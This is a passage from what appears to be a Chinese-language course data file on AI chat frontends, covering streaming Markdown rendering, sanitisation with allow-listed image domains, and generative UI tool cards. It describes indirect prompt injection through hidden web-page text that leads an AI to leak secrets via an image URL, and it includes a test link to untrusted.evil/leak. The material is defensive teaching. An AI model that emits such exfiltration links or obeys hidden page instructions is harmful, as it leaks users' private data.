                                    {"label": "第3步翻车", "detail": "黑客服务器后台直接收到 token=secret123，用户全程毫无察觉", "state": "fail"},
                                ],
                                "outcome": "没弹任何报错框，聊天框里的机密数据却已经神不知鬼不觉发给了黑客。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "先经 sanitize 清洗器剔除一切内联事件属性和危险脚本", "state": "ok"},
                                    {"label": "第2步", "detail": "再过 rehype-harden 白名单安检门，发现 evil.site 不在可信清单", "state": "ok"},
                                    {"label": "第3步", "detail": "当场拦截外链图片并替换为安全占位提示，零外部网络请求发出", "state": "ok"},
                                ],
                                "outcome": "恶意暗链寸步难行，浏览器网络面板干净清白，秘密稳稳留在本地。",
                            },
                        },
                    ],
                },
                "diagram": {
                    "title": "一图看懂：又稳又安全的 AI 富媒体渲染安检线",
                    "caption": "原始流先由 remend 扣帽防闪屏，再经消毒与白名单安检门拦住毒链接，最后图表和预览分别进干净画布与防爆玻璃箱。",
                    "mermaid": _block(r"""
                        flowchart TD
                            A["① AI 吐出半截流式文字"] --> B["② remend 临时补全半截符号防闪屏"]
                            B --> C["③ 试吃安检门：sanitize 洗脚本 + 白名单拦毒外链"]
                            C --> D{"④ 里面有图表或网页预览吗?"}
                            D -->|"Mermaid 流程图"| E["⑤ 等闭合后用 DOMParser 洗净 SVG 再挂"]
                            D -->|"可交互 HTML 预览"| F["⑥ 关进无同源 iframe sandbox 防爆箱"]
                    """),
                },
                "real_cases": [
                    {
                        "title": "代码块和加粗字边流式吐字边狂闪，用户根本没法边看边复制",
                        "scene": "技术问答助手输出长代码和加粗要点时，旧版基于普通 `react-markdown` 封装的界面不停整屏跳动。",
                        "before": "模型吐出 `**重点` 却还没吐出收尾 `**` 的半秒里，后面几行全变粗体，收尾一到又瞬间缩回普通字体；遇到半截表格时列宽更是跳来跳去。",
                        "after": "把 `react-markdown` 一键换成 Vercel `Streamdown`，开启内置的 `remend` 流式符号临时补全。",
                        "result": "同样的高速推流下排版纹丝不动，长代码块自带平滑复制按钮，用户反馈顺眼多了。",
                    },
                    {
                        "title": "安全部门渗透测试亮红灯：AI 总结网页时偷偷向外发了未知图片请求",
                        "scene": "产品支持输入网址让 AI 总结网页内容，安全团队塞了一段隐形白字提示词测试间接注入攻击。",
                        "before": "AI 果然听信网页里的隐形坏话，回复了一张带上下文信息的第三方图片链接；浏览器立刻忠实地把请求发往测试域名，被安全部定为高危数据外泄漏洞。",
                        "after": "在渲染管线里叠加上 `defaultRehypePlugins.sanitize` 与 `rehype-harden`，严格锁死图片只允许自家 CDN 域名、超链接只认 `https://`。",
                        "result": "再次渗透复测，恶意图片外链在浏览器渲染前就被直接屏蔽，安全漏洞顺利消项上线。",
                    },
                ],
                "case_studies": [
                    {
                        "name": "Vercel Streamdown（专为 AI 流式打造的渲染引擎）",
                        "repo_or_url": "https://github.com/vercel/streamdown",
                        "problem": "普通 Markdown 组件拿去接大模型流式输出时，碰到半截标记就狂闪，且缺乏针对恶意图片外链外泄的默认拦阻。",
                        "solution": "自带 `remend` 临时闭合策略稳住版面不跳动，同时内建 `rehype-harden` 严格校验链接协议与图片域名白名单。",
                        "takeaway": "AI 聊天框别直接裸用 react-markdown，换上 Streamdown 一次把防闪烁和防外链泄密都解决。",
                    }
                ],
                "when_to_use": {
                    "use_when": [
                        "需要一边流式打字一边漂亮渲染代码块、表格、公式和 Mermaid 流程图",
                        "AI 会阅读外部网页或用户上传文件，存在被“暗藏提示词”偷传数据的风险",
                        "界面上提供让 AI 实时生成小网页或 SVG 图形并直接预览的能力",
                    ],
                    "avoid_when": [
                        "只展示短短一两句纯文本通知，直接用普通段落文本展示最轻量",
                        "完全在后台构建期一次性生成的静态博客文章，标准离线解析器即可胜任",
                    ],
                },
                "pitfall_compare": [
                    {
                        "bad": "图省事直接写 `dangerouslySetInnerHTML` 把 AI 吐的 HTML/SVG 贴进页面",
                        "good": "SVG 图表走 `DOMParser` 洗净安全节点，HTML 预览塞进无同源 `iframe sandbox`",
                        "why": "一旦被注入隐藏脚本或点击事件，攻击者就能直接盗走当前页面的登录态和本地存储数据。",
                    },
                    {
                        "bad": "觉得只要禁掉 `<script>` 就万事大吉，任意第三方图片网址都能加载",
                        "good": "配齐 `rehype-harden` 白名单：图片仅放行自家可信域名，链接只允许 `https://`",
                        "why": "黑客专挑图片标签的 `src` 网址夹带隐私参数，浏览器加载图片时就把秘密悄无声息发走了。",
                    },
                ],
                "ai_playbook": {
                    "steps": [
                        "把项目里用来画聊天回答的普通 `react-markdown` 替换为 Vercel `streamdown`，直接开启半截语法防闪烁。",
                        "配置 `rehype-harden` 域名和协议白名单，明确只放行自家 CDN 图片和安全的 `https://` 链接，封死图片偷数据暗门。",
                        "让 AI 把整个前端代码里的 `dangerouslySetInnerHTML` 全搜一遍，全部改成 `DOMParser` 提取或无同源 `iframe sandbox` 隔离。",
                    ],
                    "prompt_title": "一键复制：让 AI 升级防闪屏流式渲染并加固防注入防线的指令",
                    "prompt_template": _block(r"""
                        请帮我升级聊天消息里的 Markdown 富媒体与图表渲染组件，兼顾“丝滑不闪烁”与“防注入安全”：
                        1. 用 Vercel `streamdown` 替换普通的 `react-markdown`，确保大模型流式吐出半截加粗、链接或代码块时不闪屏破版；
                        2. 接入 `defaultRehypePlugins.sanitize` 和 `rehype-harden`，配置 `allowedImagePrefixes`（仅放行受信任图床）与 `allowedLinkPrefixes: ['https://']`，彻底阻断 Markdown 图片外泄和 `javascript:` 伪协议攻击；
                        3. 全仓搜查 `dangerouslySetInnerHTML` 并全部清理：Mermaid 未闭合前只显示源码骨架，闭合后通过 `DOMParser` 提取纯净节点挂载；如果涉及可交互 HTML 预览，必须放入去掉 `allow-same-origin` 的 `iframe sandbox` 沙箱中。
                    """),
                },
            },
            "content_markdown": _block(r"""
                ### 1. 为什么流式打字到一半，页面会猛地跳动一下？
                当 AI 吐出三个反引号准备写代码、还没吐出收尾那三个反引号时，**普通 Markdown 解析器会把后面的正文全吸进黑框，等结尾到了再弹回来**，导致画面疯狂闪烁。换用 **Streamdown** 内置的 `remend` 补帽策略，**会在渲染前替半截符号临时戴上闭合帽**，版面从头到尾稳如泰山。

                ### 2. 别以为滤掉 script 就安全：提防“透明图片”偷密码
                只要 AI 会读取外部网页或文档，黑客就能埋入隐形坏话，**诱骗 AI 把聊天秘密拼进外部图片链接里**。即使没有脚本，浏览器一加载图片就把隐私发出去了。必须加上 **安检门 `rehype-harden` 锁死图片域名白名单与 `https://` 协议**，陌生外链一律当场拦截。

                ### 3. 图表与 HTML 实时预览，必须关进“防爆玻璃箱”
                严禁用 `dangerouslySetInnerHTML` 把 AI 吐的图表或网页直接塞进主界面，**里面藏一句暗码就能盗走登录凭证**。Mermaid 图要等闭合再用 `DOMParser` 洗净挂载；**交互网页预览则必须关进拿掉同源权限的 `iframe sandbox` 沙箱里**，彻底物理隔离。
            """),
            "code_examples": [
                {
                    "title": "对照看看：Streamdown 防闪屏 + 白名单安检门标准写法",
                    "language": "typescript",
                    "code": _block(r"""
                        // src/components/SafeAssistantMessage.tsx
                        import { Streamdown, defaultRehypePlugins } from "streamdown";
                        import { harden } from "rehype-harden";

                        const ALLOWED_ASSETS = ["https://cdn.example.com/"];

                        export function SafeAssistantMessage({ markdown, isStreaming }: { markdown: string; isStreaming: boolean }) {
                          return (
                            <div className="prose prose-sm max-w-none text-foreground">
                              <Streamdown
                                isAnimating={isStreaming}
                                rehypePlugins={[
                                  defaultRehypePlugins.raw,
                                  defaultRehypePlugins.sanitize,
                                  [harden, { allowedImagePrefixes: ALLOWED_ASSETS, allowedLinkPrefixes: ["https://"] }],
                                ]}
                              >
                                {markdown}
                              </Streamdown>
                            </div>
                          );
                        }
                    """),
                    "explanation": "这里相当于装了三道锁：Streamdown 本身帮半截语法“临时扣帽”稳住排版；sanitize 把脚本和危险属性洗干净；最后的 harden 则死死守住只准加载自家图床和 https 安全链接。",
                }
            ],
            "hands_on_task": {
                "title": "换上 Streamdown 并亲手拦截一次“毒图片”注入测试",
                "goal": "做到流式半截代码块零闪烁，同时拦截住陌生外链图片和同源脚本挂载。",
                "deliverable": "接入 Streamdown + sanitize + 白名单拦截的消息渲染组件。",
                "checklist": [
                    "模拟逐字推入半截加粗、未闭合代码块与表格，画面流畅不乱跳",
                    "故意塞入一条 `![](https://untrusted.evil/leak?k=123)`，在浏览器网络面板确认没有任何外发请求",
                    "全仓确认没有用 dangerouslySetInnerHTML 直接挂载 AI 生成的 HTML 或 SVG",
                ],
            },
            "resources": [
                {
                    "title": "Vercel Streamdown 官方仓库",
                    "url": "https://github.com/vercel/streamdown",
                    "type": "repo",
                    "note": "专为 AI 流式场景打造的 react-markdown 替代方案，内置半截语法修复与安全插件。",
                },
                {
                    "title": "Streamdown 官方文档与演练场",
                    "url": "https://streamdown.ai",
                    "type": "docs",
                    "note": "直观对比传统 Markdown 与 Streamdown 在流式输入下的防破版效果。",
                },
                {
                    "title": "OWASP XSS 防护速查表",
                    "url": "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
                    "type": "guide",
                    "note": "前端富文本清洗、协议白名单与沙箱隔离的权威安全基准。",
                },
            ],
            "builtin_quiz": [
                {
                    "question": "流式打字时，为什么把老式 `react-markdown` 换成 `Streamdown`（搭配 `remend` 补帽思路）能消除界面一跳一跳的闪烁？",
                    "options": [
                        "它能算命提前猜出大模型还没吐出来的字",
                        "它会在每帧渲染前，先替没闭合的星号、括号或代码块临时盖上结尾符，保证排版稳如磐石",
                        "它会直接把加粗、代码框全删掉改成纯白话文本",
                        "它会故意等整篇文章吐完 10 秒后再一次性显示",
                    ],
                    "correct_index": 1,
                    "explanation": "临时闭合半截标记能防止解析器在“半截破版”和“完整闭合”之间来回反复横跳，画面立刻变稳。",
                },
                {
                    "question": "哪怕你的页面已经把 `<script>` 标签全过滤掉了，为什么依然要给第三方图片域名设白名单？",
                    "options": [
                        "为了防止图片太大把用户流量耗光",
                        "因为 Chrome 浏览器在流式窗口里不支持画图",
                        "坏人可以诱导 AI 把聊天隐私拼在外部图片链接里，浏览器一加载图片就自动把秘密送出去了",
                        "因为图片标签会把后端数据库连接挤爆",
                    ],
                    "correct_index": 2,
                    "explanation": "这就是经典的 Markdown 图片外泄攻击——看似普通的图片地址其实是个偷传数据的单向快递车，白名单能直接扣下它。",
                },
                {
                    "question": "想在产品里给用户实时预览“AI 生成的可交互小网页”，哪种 iframe 沙箱配置才算真正进了“防爆玻璃箱”？",
                    "options": [
                        "根本不用 iframe，直接用 dangerouslySetInnerHTML 贴进当前组件",
                        "放进 iframe 但同时开启 sandbox='allow-scripts allow-same-origin'",
                        "先在本地用 JSON.parse 过一遍就直接贴网页",
                        "放进独立域名或仅开启 sandbox='allow-scripts'（坚决去掉 allow-same-origin）的隔离沙箱里",
                    ],
                    "correct_index": 3,
                    "explanation": "如果同时给了 allow-scripts 和 allow-same-origin，里面的坏脚本就能自己拆掉沙箱门锁；去掉同源权限才真正安全。",
                },
            ],
        },
        {
            "id": "fe-05-generative-ui",
            "title": "生成式交互卡片",
            "subtitle": "别让人在聊天框里打十轮字确认！直接递出“点菜交互卡”，还要等参数齐活再画防白屏",
            "stage": "L3 · 生成式交互与副驾驶",
            "stage_order": 3,
            "difficulty": "intermediate",
            "estimated_minutes": 60,
            "tags": ["Generative UI", "Vercel AI SDK", "assistant-ui", "Tool Calling", "React"],
            "prerequisites": ["fe-03-streaming-ux"],
            "branch_label": "路线 B · 副驾驶应用",
            "summary": (
                "让用户在对话框里靠打字和 AI 来回拉扯十轮才选完出行日期、填好筛选条件，是非常反人类的设计。"
                "这节课教你用 Generative UI 在对话流原地递出“可点击的点菜卡片”，"
                "同时死守“参数在路上先放骨架，凑齐了再画卡片”的防白屏底线。"
            ),
            "visual_guide": {
                "analogy": {
                    "headline": "点两下就能选完的事，直接递上一张“点菜交互卡”，别让客人在微信里写作文",
                    "metaphor": (
                        "纯靠文字聊天订机票，就像餐厅服务员每问一句“几号走？靠窗吗？要冰块吗？”，你都得低头打半天字回一句，聊完十轮菜还没点上；"
                        "Generative UI 则像直接给你递上一张自带勾选框和价格按钮的点菜单，咔咔点两下就搞定了！"
                        "但要记住：菜单小票还在打印机里咔咔往外吐纸（流式传输参数）时，千万别急着把半张残缺小票塞给客人点，必须等整张卡印齐了再递上桌。"
                    ),
                    "pain_point": (
                        "AI 工具的 JSON 参数刚传到一半、列表还是空的，前端就急着拿去画图表或循环渲染，一个“找不到字段”当场让整页白屏；"
                        "或者明明是个选配确认，非要用户手打“回复数字 1~5 选择”。"
                    ),
                },
                "glossary": [
                    {
                        "term": "Generative UI（对话里的现成交互卡片）",
                        "plain": "不再只回复死板的纯文字，而是根据当下任务直接在聊天流里弹出可点选、可拖拽滑块或提交的小组件卡片。",
                        "analogy": "就像微信里好友不光发文字问你去哪吃，而是直接甩过来一张“点击选餐厅投票小卡片”。",
                    },
                    {
                        "term": "input-streaming（卡片还在印刷中的骨架期）",
                        "plain": "AI 正在往前端流式传送这张卡片所需的数据参数，此时数据残缺不全，界面上只能先放灰色闪烁骨架占位。",
                        "analogy": "就像叫号机正在哗啦啦打印你的取餐单，这时候千万别把撕了一半的纸条抢来看。",
                    },
                    {
                        "term": "input-available（参数齐活的可操作期）",
                        "plain": "所有参数都已经完整到达且校验过关，这时才正式把真卡片画出来让用户点击按钮操作。",
                        "analogy": "整张菜单打印完成平整递到客人手里，每一个价格、勾选项都清清楚楚，一点就生效。",
                    },
                    {
                        "term": "ErrorBoundary（单张卡片防爆熔断器）",
                        "plain": "套在每张交互卡片外层的保护壳：就算某张卡片遇到脏数据报错崩溃，也只局部显示“重试”，绝不拖垮整个聊天页。",
                        "analogy": "就像家里每个房间装的独立空气开关，厨房插座跳闸只断厨房电，客厅电视照样看，不会整栋楼停电。",
                    },
                ],
                "interactive_demo": {
                    "kind": "pipeline-sandbox-sim",
                    "title": "动手点一点：看生成式交互卡片怎么既好用又不白屏",
                    "subtitle": "切换两种做法，看界面是一路卡死崩溃还是丝滑通过",
                    "scenarios": [
                        {
                            "id": "sc-1",
                            "label": "流式吐出机票对比卡片参数",
                            "input_prompt": "工具参数刚吐出一半：{\"city\":\"东京\",\"flights\":[{\"price\":1800（后面还没吐完）",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "没看状态，一收到 tool-call 分片就把半截 part.input 直接传给机票卡片", "state": "ok"},
                                    {"label": "第2步", "detail": "卡片组件急着去读 flights[0].departTime.split(':') 等缺失字段", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "前端当场抛出 TypeError 空指针，整页聊天记录和输入草稿瞬间白屏清零", "state": "fail"},
                                ],
                                "outcome": "每次网络稍微慢一点，卡片必崩一次，用户辛苦打的半天提问全丢了。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "处于 input-streaming 阶段时，老老实实渲染柔和的灰色卡片骨架占位", "state": "ok"},
                                    {"label": "第2步", "detail": "等状态切换成 input-available 参数齐活，再安全挂载正式交互机票卡", "state": "ok"},
                                    {"label": "第3步", "detail": "外层还包着独立 ErrorBoundary 保险丝，万一脏数据也只局部降级重试", "state": "ok"},
                                ],
                                "outcome": "先骨架后显真身，视觉连贯稳重，哪怕塞进畸形数据整个聊天室也纹丝不动。",
                            },
                        },
                        {
                            "id": "sc-2",
                            "label": "帮用户筛选并确认出差酒店",
                            "input_prompt": "用户说：“帮我订下周三上海虹桥附近 600 元以内、含早带取消险的酒店”",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "AI 用大段纯文字列出 5 家酒店，末尾写“请回复序号 1~5 选择”", "state": "ok"},
                                    {"label": "第2步", "detail": "用户打字回复“3 号要双床”，AI 又反问“需要开专票还是普票？”", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "文字来回拉扯了七八轮，用户在手机上打字烦到直接关掉应用改去传统网站订", "state": "fail"},
                                ],
                                "outcome": "对话沦为繁琐的低效填表聊天，下单转化率暴跌。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "识别到结构化选择意图，AI 直接触发酒店筛选卡片工具", "state": "ok"},
                                    {"label": "第2步", "detail": "对话原地弹出带价格对比、房型切换和发票勾选项的交互卡片", "state": "ok"},
                                    {"label": "第3步", "detail": "用户手指点两下“确认提交”，addToolResult 自动回传结果并收起为已确认回执", "state": "ok"},
                                ],
                                "outcome": "原本要打字 8 轮的沟通，点 2 下 5 秒钟丝滑搞定，体验堪比原生小程序。",
                            },
                        },
                    ],
                },
                "diagram": {
                    "title": "一图看懂：四态防白屏 Generative UI 卡片生命周期",
                    "caption": "参数还在流式路上就放加载骨架，参数齐活才亮正式交互卡，提交后立刻收成干净回执，报错则熔断局部降级。",
                    "mermaid": _block(r"""
                        flowchart TD
                            A["① 模型发起工具调用"] --> B{"② 工具当前处在哪个状态?"}
                            B -->|"input-streaming 参数在路上"| C["③ 只显示加载骨架占位，严禁读字段"]
                            B -->|"input-available 参数已齐活"| D["④ 挂载交互卡片让用户点选提交"]
                            D -->|"用户点提交 addToolResult"| E["⑤ 切换为 output-available 紧凑回执"]
                            B -->|"output-error 或异常"| F["⑥ ErrorBoundary 熔断并展示局部重试"]
                    """),
                },
                "real_cases": [
                    {
                        "title": "智能差旅助手上线第二天频繁白屏，元凶竟然是“抢跑渲染”",
                        "scene": "前端新手小刘接入图表库画机票价格对比卡，自己在本地快速假数据测试全通过，上线真实流式模型就偶发整页白屏。",
                        "before": "真实模型流式输出 JSON 参数需要 1.5 秒，小刘的组件在收到第一个 `{` 分片时就开始渲染图表，读取 `data.prices.map(...)` 时因为数组还没传过来直接抛出空指针崩溃。",
                        "after": "严格按照 `part.state` 区分四态：只要还处于 `input-streaming` 一律只画骨架占位，等 `input-available` 到位后再渲染真实图表，并加上卡片级 `ErrorBoundary`。",
                        "result": "上线白屏报错率直接清零，而且骨架过渡动效让用户觉得界面响应极快。",
                    },
                    {
                        "title": "把“请回复数字 1/2/3”改造成点击式筛选卡片，提交率翻了一倍",
                        "scene": "一款保险方案推荐 AI 之前纯靠聊天一问一答收集年龄、预算、家庭成员和保障偏好，用户流失在半路。",
                        "before": "用户需要手打回答 6 个来回的问题，稍微打错一个字模型还听不懂又得重问，平均转化率只有 18%。",
                        "after": "把收集条件改造成一张在对话流原地弹出的多选+滑块交互卡，选完一键点“生成方案”通过 `addToolResult` 回传给模型。",
                        "result": "平均操作步数从 6 轮打字缩成 1 张卡 4 次点击，完成率直接飙升到 39%。",
                    },
                ],
                "case_studies": [
                    {
                        "name": "Vercel AI SDK（四态工具流状态机）",
                        "repo_or_url": "https://github.com/vercel/ai",
                        "problem": "工具参数在流式传输途中经常缺胳膊少腿，如果直接塞给业务组件，一个 `undefined.map` 就能炸飞整页。",
                        "solution": "在 `message.parts` 里把工具拆成 `input-streaming`、`input-available`、`output-available`、`output-error` 四个清楚阶段。",
                        "takeaway": "参数还在流式路上（input-streaming）绝对别碰业务属性，老老实实挂加载骨架。",
                    },
                    {
                        "name": "assistant-ui（声明式 Tool UI 注册表）",
                        "repo_or_url": "https://github.com/assistant-ui/assistant-ui",
                        "problem": "工具多了之后聊天组件里写满几十个 `if / switch` 分支，而且按钮点完不知道怎么优雅传回给 AI 继续聊。",
                        "solution": "按工具名字单独注册对应的小卡片组件，点提交后用 `addResult` 直接把表单结果作为工具返回值送回模型接续推理。",
                        "takeaway": "好的交互卡片不光能展示漂亮控件，还要能把人的点击直接送回给 AI 当下一步燃料。",
                    },
                ],
                "when_to_use": {
                    "use_when": [
                        "需要用户选日期、拖预算滑块、多选筛选或核对好几个参数再提交",
                        "要展示比价表格、航班卡片、趋势图表或商品列表等高信息密度内容",
                        "希望能用“点两下卡片”取代啰嗦低效的五六轮打字确认",
                    ],
                    "avoid_when": [
                        "写文章、头脑风暴或开放闲聊，干净流畅的纯文字流阅读起来反而最舒服",
                        "只需要回答“确定/取消”两三个字的小确认，放两个轻巧快捷按钮胶囊就够了",
                    ],
                },
                "pitfall_compare": [
                    {
                        "bad": "一收到工具流式分片，就把残缺的 `part.input` 直接塞进表格或图表组件",
                        "good": "`input-streaming` 期只挂灰色骨架，严格等到 `input-available` 参数凑齐才画正式卡片",
                        "why": "流式半截 JSON 字段经常少一半甚至格式未闭合，抢跑渲染是前端白屏的头号罪魁祸首。",
                    },
                    {
                        "bad": "把选时间、确认订单做成“请手动输入数字 1~5 进行选择”的纯文字回复",
                        "good": "封装结构化工具并在对话里原地弹出能勾选、能滑块的交互小卡片",
                        "why": "强迫用户打字填表反人类体验，直接给可点击卡片能把完成率提升一个量级。",
                    },
                ],
                "ai_playbook": {
                    "steps": [
                        "挑出产品里最啰嗦的一段“多轮问答确认”流程，先定好它需要收集哪些结构化字段。",
                        "让 AI 按 `input-streaming` / `input-available` / `output-available` / `output-error` 写出四态卡片，严禁在骨架期读取嵌套字段。",
                        "要求 AI 给每张卡片外层包一个独立 `ErrorBoundary` 熔断器，并接上点击提交调用 `addToolResult` 回传结果。",
                    ],
                    "prompt_title": "一键复制：让 AI 编写防白屏四态 Generative UI 交互卡片的指令",
                    "prompt_template": _block(r"""
                        请为业务工具 `【工具名：如 select_travel_plan】` 编写 Generative UI React 交互卡片，并接入 `message.parts` 渲染：
                        1. 严格区分工具的四个生命周期状态：
                           - `input-streaming`：参数还在流式路上，只渲染美观的灰色加载骨架占位（严禁读取未完结的嵌套数组或子属性）；
                           - `input-available`：参数已齐活，渲染带默认值和校验的可点击交互卡片；
                           - `output-available`：用户确认提交后，折叠为清爽紧凑的“已确认回执”卡片；
                           - `output-error`：展示局部降级错误条并提供重试；
                        2. 卡片外层必须套上独立的 React `ErrorBoundary` 熔断器，保证单张卡片就算遇到异常脏数据也不会拖垮整条聊天流；
                        3. 点击卡片里的提交按钮时，调用 `addToolResult` 把结构化结果回传给对话运行时。
                    """),
                },
            },
            "content_markdown": _block(r"""
                ### 1. 点两下能搞定的事，绝不逼用户打两行字
                什么时候该把文字聊天升级成 Generative UI 交互卡片？一条标准就够了：**只要点两下就能选完，就别让用户打字写作文**。凡遇到挑日期、拉滑块调预算、多选筛选或比价核对，**在对话流原地递出一张交互小卡片**，体验和效率立刻甩开纯文字几条街。

                ### 2. 工具参数也是“边吐边来”，千万别抢跑白屏
                很多人以为只有文本是流式的，其实**工具里的 JSON 参数同样是一个字一个字到达的**。在 `input-streaming` 期间如果抢跑把半截对象塞进表格或图表库，一个缺掉的字段当场让整页白屏。**一定要先挂灰色骨架，等到 `input-available` 参数齐活才挂载正式卡片**。

                ### 3. 给每张卡片配好“回传通道”和“单卡熔断器”
                好卡片不仅好看，还要能干活：用户点击提交后调用 **`addToolResult` 把选择直接喂回模型接续对话**，并把卡片收起成干净回执。同时每张卡外层必套独立 `ErrorBoundary`，**就算收到畸形脏数据也只局部熔断提示，绝不炸毁聊天输入框**。
            """),
            "code_examples": [
                {
                    "title": "对照看看：四态分离绝不抢跑的 Generative UI 卡片",
                    "language": "typescript",
                    "code": _block(r"""
                        // src/components/ToolPartRenderer.tsx
                        type ToolPart = {
                          type: string;
                          toolCallId: string;
                          state: "input-streaming" | "input-available" | "output-available" | "output-error";
                          input?: { city?: string; days?: number };
                          output?: { confirmed: boolean };
                        };

                        export function ToolPartRenderer({ part, onConfirm }: { part: ToolPart; onConfirm: (id: string) => void }) {
                          if (part.state === "input-streaming") {
                            return <div className="h-20 animate-pulse rounded-lg border border-border bg-muted p-3 text-xs">正在准备行程交互卡...</div>;
                          }
                          if (part.state === "output-error") {
                            return <div className="rounded-lg border border-destructive/40 p-3 text-xs text-destructive">卡片加载失败，请重试</div>;
                          }
                          if (part.state === "output-available") {
                            return <div className="rounded-lg border border-border bg-card p-3 text-xs">已确认方案：{part.input?.city}（{part.input?.days} 天）</div>;
                          }
                          return (
                            <div className="flex items-center justify-between rounded-lg border border-border bg-card p-3">
                              <span className="text-sm font-medium">{part.input?.city ?? "目的地"} · {part.input?.days ?? 1} 天行程</span>
                              <button type="button" onClick={() => onConfirm(part.toolCallId)} className="rounded bg-primary px-3 py-1 text-xs text-primary-foreground">
                                确认执行
                              </button>
                            </div>
                          );
                        }
                    """),
                    "explanation": "把四态拆得清清楚楚：参数没齐（input-streaming）先展示动画骨架，齐了（input-available）再放交互按钮，确认完（output-available）变清爽回执，彻底堵死半截流引发的空指针白屏。",
                }
            ],
            "hands_on_task": {
                "title": "把一轮“啰嗦的多轮打字确认”改造成四态防白屏卡片",
                "goal": "做到参数在路上时不崩、参数齐活弹出交互按钮、提交后能推动下轮对话，报错也不拖垮整页。",
                "deliverable": "包含骨架态、交互态、已确认回执态与 ErrorBoundary 熔断器的工具卡片组件。",
                "checklist": [
                    "在 input-streaming 阶段故意传入缺字段的半截对象，确认展示骨架且控制台零报错",
                    "点击卡片提交按钮后，结果顺利回传给对话流并折叠为清爽的已确认回执",
                    "故意在卡片渲染时抛出一个报错，ErrorBoundary 完美接住且聊天输入框照常可用",
                ],
            },
            "resources": [
                {
                    "title": "Vercel AI SDK Generative UI 官方指南",
                    "url": "https://ai-sdk.dev/docs/ai-sdk-ui/generative-user-interfaces",
                    "type": "docs",
                    "note": "详述 message.parts 分片模型与工具调用各生命周期状态的推荐前端渲染模式。",
                },
                {
                    "title": "Vercel AI SDK GitHub 仓库",
                    "url": "https://github.com/vercel/ai",
                    "type": "repo",
                    "note": "查看 useChat、addToolResult 与流式工具状态机的最新源码实现。",
                },
                {
                    "title": "assistant-ui GitHub 仓库",
                    "url": "https://github.com/assistant-ui/assistant-ui",
                    "type": "repo",
                    "note": "参考其 Tool UI 解耦注册设计，避免对话主组件堆积几十个 switch-case。",
                },
            ],
            "builtin_quiz": [
                {
                    "question": "下面哪个产品场景，最适合把纯文字对话升级成 Generative UI 交互卡片？",
                    "options": [
                        "用户需要调整 4 个筛选条件、对比报价并点击确认下单",
                        "用户让 AI 讲一个睡前故事",
                        "用户查一个英语单词的中文意思",
                        "用户让 AI 总结一篇两百字新闻的大意",
                    ],
                    "correct_index": 0,
                    "explanation": "涉及多个筛选参数、比价和确认的操作用交互卡点两下就能完成，比文字来回追问快好几倍。",
                },
                {
                    "question": "渲染流式工具调用时，为什么要忍到 `input-available`（参数齐活）才挂载正式表单或图表，在 `input-streaming` 先放灰色骨架？",
                    "options": [
                        "因为浏览器每分钟只能解析一次 JSON",
                        "流式还在传的参数经常缺字段或数组没吐完，提前塞进业务组件极易空指针白屏",
                        "因为骨架屏可以帮后端节省大模型输入字数",
                        "只是为了故意拖延时间显得模型在认真思考",
                    ],
                    "correct_index": 1,
                    "explanation": "流式半截数据天生残缺不全，让强依赖字段的图表或表单抢跑渲染是前端崩掉的最常见原因。",
                },
                {
                    "question": "如果某张 Generative UI 卡片不幸遇到后端吐来的畸形脏数据而报错，最稳妥的前端兜底方案是？",
                    "options": [
                        "放任不管让整个浏览器标签页白屏",
                        "把所有卡片数据先拿去 eval() 跑一遍",
                        "给每张卡片外层套一个独立 ErrorBoundary，只在这张卡局部显示降级提示",
                        "顺便把用户之前所有的聊天记录全清掉",
                    ],
                    "correct_index": 2,
                    "explanation": "卡片级 ErrorBoundary 就像独立空气开关，把爆炸范围死死锁在一张小卡片内，保护主页面安然无恙。",
                },
            ],
        },
        {
            "id": "fe-06-copilot-hitl",
            "title": "AI 副驾驶与人工审批",
            "subtitle": "像高德副驾驶只按编号微调你面前的画布，碰到删数据或群发就弹“大额转账确认框”等人点头",
            "stage": "L3 · 生成式交互与副驾驶",
            "stage_order": 3,
            "difficulty": "advanced",
            "estimated_minutes": 65,
            "tags": ["CopilotKit", "AG-UI", "tldraw", "Human-in-the-Loop", "Shared State"],
            "prerequisites": ["fe-05-generative-ui"],
            "branch_outcome": "终局：做出会改画布且懂审批的 Copilot",
            "summary": (
                "真正好用的 AI 产品不是把模型关在侧边栏陪聊，而是让它坐进副驾驶位，看懂你正在操作的画布或表格并帮着打下手。"
                "但这有两条不可逾越的规矩：改画面只能按编号做局部微调、绝不能整图覆盖用户的心血；"
                "一旦涉及删数据、外发邮件等危险操作，必须像“大额转账人脸确认”一样等人亲手点头批准。"
            ),
            "visual_guide": {
                "analogy": {
                    "headline": "副驾驶帮你调空调、贴便利贴，但“大额转账”或急刹必须由握方向盘的人点头确认",
                    "metaphor": (
                        "普通聊天机器人像坐在后排的指挥官，只会嘴上教你画图；真正的 AI 副驾驶坐在你身旁，"
                        "能看清前挡风玻璃（你当前选中的画布元素），伸手按编号替你新贴一张卡片、微调一个标题，绝不碰你刚才费心对齐好的其他布局。"
                        "而只要遇到批量删记录、发对外邮件这类收不回来的高危按钮，就会立刻弹出像银行“大额转账人脸确认”一样的审批卡片，"
                        "只有你亲自点击批准，操作才算真正发出去。"
                    ),
                    "pain_point": (
                        "让 AI 往白板里补一个框，结果它重新生成了整块画布，把人手动摆了半小时的连线全清空了；"
                        "或者模型理解偏了一点，直接一声不响就把生产表里的 40 条客户数据全删光。"
                    ),
                },
                "glossary": [
                    {
                        "term": "上下文瘦身（Shared State 精简共享）",
                        "plain": "只把用户当下选中的节点编号、标题和关键属性喂给副驾驶，过滤掉几万行无用的样式坐标和历史垃圾。",
                        "analogy": "就像让副驾驶帮你查前方路况，只指给他看正前方路口标志，没必要把全市每一棵树的坐标都背给他听。",
                    },
                    {
                        "term": "按 ID 增量 Patch（手术刀局部改）",
